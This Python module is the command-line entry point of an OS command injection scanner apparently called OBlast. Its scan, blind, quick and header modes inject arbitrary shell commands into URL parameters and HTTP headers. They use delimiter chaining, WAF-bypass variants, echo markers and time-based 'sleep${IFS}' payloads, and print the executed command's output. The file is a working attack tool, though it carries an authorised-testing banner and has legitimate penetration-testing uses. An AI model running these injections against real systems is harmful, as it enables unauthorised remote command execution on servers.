"""Argument parser, non-interactive runner and entry point."""

from __future__ import annotations

import sys
import time
import signal
import argparse
import textwrap
from datetime import datetime

from . import DEV, SITE, TOOL
from .config import TIMEOUT
from .deps import requests
from .http import _extract_between, _make_echo_payload, _make_markers, _send, _session
from .identity import _norm_version
from .menu import main_menu
from .model import Finding
from .payloads import DELIMITERS_ECHO, DELIMITERS_SLEEP, _waf_variants
from .report import _save_report
from .ui import C, _err, _info, _pwn, _warn, clear, color


def _build_arg_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="oblast",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description=textwrap.dedent(f"""\
            {TOOL} v{_norm_version()} — OS Command Injection Scanner
            {DEV}  ·  {SITE}
            AUTHORISED SECURITY TESTING USE ONLY.
        """),
        epilog=textwrap.dedent("""\
            examples:
              oblast                                    # interactive TUI
              oblast scan  -u http://t.com/p.php?id=1 -p id
              oblast blind -u http://t.com/p.php?id=1 -p id -s 5
              oblast quick -u http://t.com/p.php?id=1 -p id -c id --delim ";"
        """),
    )
    parser.add_argument("--version", action="version",
                        version=f"{TOOL} v{_norm_version()}")

    sub = parser.add_subparsers(dest="mode")

    def _add_common(p: argparse.ArgumentParser) -> None:
        p.add_argument("-u", "--url",    required=True, metavar="URL",
                       help="Target URL")
        p.add_argument("-p", "--param",  required=True, metavar="PARAM",
                       help="Target parameter name")
        p.add_argument("-m", "--method", default="GET",
                       choices=["GET", "POST", "HEADER"],
                       help="HTTP method (default: GET)")
        p.add_argument("--proxy",   default=None, metavar="PROXY",
                       help="HTTP proxy URL  e.g. http://127.0.0.1:8080")
        p.add_argument("--cookies", default=None, metavar="COOKIES",
                       help="Cookie string  e.g. 'PHPSESSID=abc;token=xyz'")
        p.add_argument("--timeout", type=int, default=TIMEOUT, metavar="SEC",
                       help=f"Request timeout in seconds (default: {TIMEOUT})")
        p.add_argument("-o", "--output",
                       choices=["txt", "json", "md", "both", "all"],
                       default="txt",
                       help="Report format (default: txt)")
        p.add_argument("--no-waf", action="store_true",
                       help="Disable WAF bypass variants")

    # ── scan
    p_scan = sub.add_parser("scan", help="Full echo-marker injection scan")
    _add_common(p_scan)
    p_scan.add_argument("-c", "--cmd", default="id", metavar="CMD",
                        help="OS command to inject (default: id)")

    # ── blind
    p_blind = sub.add_parser("blind", help="Time-based blind injection scan")
    _add_common(p_blind)
    p_blind.add_argument("-s", "--sleep", type=int, default=5, metavar="SEC",
                          help="Sleep duration in seconds (default: 5)")

    # ── quick
    p_quick = sub.add_parser("quick", help="Single-payload quick test")
    _add_common(p_quick)
    p_quick.add_argument("-c", "--cmd",  default="id", metavar="CMD",
                          help="OS command (default: id)")
    p_quick.add_argument("--delim",      default=";",  metavar="DELIM",
                          help="Injection delimiter (default: ;)")

    # ── dryrun (no network)
    p_dry = sub.add_parser("dryrun", help="Preview payloads without sending requests")
    p_dry.add_argument("-u", "--url", default="http://target.example/?id=1")
    p_dry.add_argument("-p", "--param", default="id")
    p_dry.add_argument("-m", "--method", default="GET",
                       choices=["GET", "POST", "HEADER"])
    p_dry.add_argument("-c", "--cmd", default="id")
    p_dry.add_argument("--no-waf", action="store_true")
    p_dry.add_argument("--limit", type=int, default=40,
                       help="Max payloads to print (default 40)")

    # ── headers
    p_hdr = sub.add_parser("headers", help="Header injection scan")
    _add_common(p_hdr)
    p_hdr.add_argument("-c", "--cmd", default="id", metavar="CMD")

    return parser


def _run_cli(args: argparse.Namespace) -> None:
    """Non-interactive CLI runner — suitable for scripting and automation."""
    global TIMEOUT
    mode = args.mode

    # dryrun never opens a network session
    if mode == "dryrun":
        waf = not args.no_waf
        mark_s, mark_e = _make_markers()
        variants = _waf_variants(args.cmd) if waf else [args.cmd]
        n = 0
        for delim in DELIMITERS_ECHO:
            for cv in variants:
                pl = _make_echo_payload(delim, cv, mark_s, mark_e)
                n += 1
                if n <= args.limit:
                    print(f"{n:03}  {args.method}  {args.param}  "
                          f"{repr(delim)}  {pl}")
        print(f"# total={n}  markers={mark_s}/{mark_e}  (no requests sent)")
        return

    TIMEOUT = getattr(args, "timeout", TIMEOUT)
    session  = _session(getattr(args, "proxy", None),
                        getattr(args, "cookies", None))
    findings: list[Finding] = []
    ts       = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    # ── scan ────────────────────────────────────────────────────
    if mode == "scan":
        waf            = not args.no_waf
        mark_s, mark_e = _make_markers()
        tested         = 0
        for delim in DELIMITERS_ECHO:
            if findings:
                break
            for cv in (_waf_variants(args.cmd) if waf else [args.cmd]):
                payload    = _make_echo_payload(delim, cv, mark_s, mark_e)
                resp, elapsed = _send(session, args.url,
                                       args.method, args.param,
                                       payload, timeout=args.timeout)
                tested += 1
                if resp:
                    out = _extract_between(resp.text, mark_s, mark_e)
                    if out:
                        _pwn(f"CONFIRMED  {repr(delim)}  "
                             f"{elapsed:.0f}ms")
                        for line in out.splitlines()[:20]:
                            print(f"    {line}")
                        findings.append(Finding(
                            args.url, args.method, args.param,
                            repr(delim), payload, args.cmd, out,
                            "echo-marker", elapsed,
                            status_code=resp.status_code))
                        break
        if not findings:
            _info("No injection confirmed via echo-marker.")
        else:
            fmts = {"both": ["txt", "json"], "all": ["txt", "json", "md"]}.get(
                args.output, [args.output])
            for fmt in fmts:
                _save_report(args.url, findings, ts, tested, fmt)

    # ── blind ───────────────────────────────────────────────────
    elif mode == "blind":
        sleep_sec = args.sleep
        threshold = sleep_sec * 0.75
        times = []
        for _ in range(3):
            t0 = time.perf_counter()
            _send(session, args.url, args.method, args.param, "1",
                  timeout=args.timeout)
            times.append(time.perf_counter() - t0)
        base_s = sum(times) / len(times)
        _info(f"Baseline avg: {base_s * 1000:.0f}ms")

        tested = 0
        for delim in DELIMITERS_SLEEP:
            if findings:
                break
            for ifs in ("${IFS}", " "):
                pl = f"1{delim}sleep{ifs}{sleep_sec}"
                t0 = time.perf_counter()
                resp, _ = _send(session, args.url, args.method,
                                 args.param, pl,
                                 timeout=sleep_sec + 12)
                tested += 1
                actual_s = time.perf_counter() - t0
                if actual_s > base_s + threshold:
                    _pwn(f"BLIND CONFIRMED  {repr(delim)}"
                         f"  {actual_s * 1000:.0f}ms")
                    findings.append(Finding(
                        args.url, args.method, args.param,
                        repr(delim), pl, f"sleep {sleep_sec}",
                        f"Delayed {actual_s * 1000:.0f}ms",
                        "time-based", actual_s * 1000,
                        status_code=resp.status_code if resp else 0))
                    break
        if not findings:
            _info("No blind injection confirmed.")
        else:
            fmts = {"both": ["txt", "json"], "all": ["txt", "json", "md"]}.get(
                args.output, [args.output])
            for fmt in fmts:
                _save_report(args.url, findings, ts, tested, fmt)

    # ── quick ───────────────────────────────────────────────────
    elif mode == "quick":
        mark_s, mark_e = _make_markers()
        payload        = _make_echo_payload(
            args.delim, args.cmd, mark_s, mark_e)
        _info(f"Payload: {payload}")
        resp, elapsed  = _send(session, args.url, args.method,
                                args.param, payload,
                                timeout=args.timeout)
        if resp:
            out = _extract_between(resp.text, mark_s, mark_e)
            if out:
                _pwn(f"CONFIRMED  {elapsed:.0f}ms")
                for line in out.splitlines()[:30]:
                    print(f"    {line}")
                findings.append(Finding(
                    args.url, args.method, args.param,
                    repr(args.delim), payload, args.cmd, out,
                    "echo-marker", elapsed,
                    status_code=resp.status_code))
                fmts = (["txt", "json"] if args.output == "both"
                        else [args.output])
                for fmt in fmts:
                    _save_report(args.url, findings, ts, 1, fmt)
            else:
                _warn("Markers not found in response.")
        else:
            _err("No response received.")

    elif mode == "headers":
        mark_s, mark_e = _make_markers()
        header_targets = [
            "User-Agent", "Referer", "X-Forwarded-For", "X-Client-IP",
            "X-Real-IP", "X-Originating-IP", "Cookie",
        ]
        tested = 0
        for header in header_targets:
            if findings:
                break
            for delim in (";", "&&", "|", "%0a"):
                payload = _make_echo_payload(delim, args.cmd, mark_s, mark_e, "test")
                resp, elapsed = _send(session, args.url, "HEADER", header,
                                       payload, timeout=args.timeout, quiet=True)
                tested += 1
                if resp and mark_s in resp.text and mark_e in resp.text:
                    out = _extract_between(resp.text, mark_s, mark_e) or ""
                    _pwn(f"HEADER {header} via {repr(delim)}")
                    findings.append(Finding(
                        args.url, "HEADER", header, repr(delim), payload,
                        args.cmd, out, "header-echo-marker", elapsed,
                        status_code=resp.status_code))
                    break
        if findings:
            fmts = {"both": ["txt", "json"], "all": ["txt", "json", "md"]}.get(
                args.output, [args.output])
            for fmt in fmts:
                _save_report(args.url, findings, ts, tested, fmt)
        else:
            _info("No header injection confirmed.")


def _handle_sigterm(signum: int, frame) -> None:  # type: ignore[type-arg]
    clear()
    print(color(f"\n  [!] OBlast terminated.  {DEV}  ·  {SITE}\n",
                C.YELLOW))
    sys.exit(0)


def main() -> None:
    signal.signal(signal.SIGTERM, _handle_sigterm)

    if len(sys.argv) == 1:
        # No arguments → launch interactive TUI
        try:
            main_menu()
        except KeyboardInterrupt:
            clear()
            print(color(
                f"\n  [!] OBlast interrupted.  {DEV}  ·  {SITE}\n",
                C.YELLOW))
            sys.exit(0)
    else:
        # Arguments present → CLI mode
        parser = _build_arg_parser()
        args   = parser.parse_args()
        if args.mode is None:
            parser.print_help()
            sys.exit(1)
        try:
            _run_cli(args)
        except KeyboardInterrupt:
            print(color(f"\n  [!] Interrupted.", C.YELLOW))
            sys.exit(0)


if __name__ == "__main__":
    main()
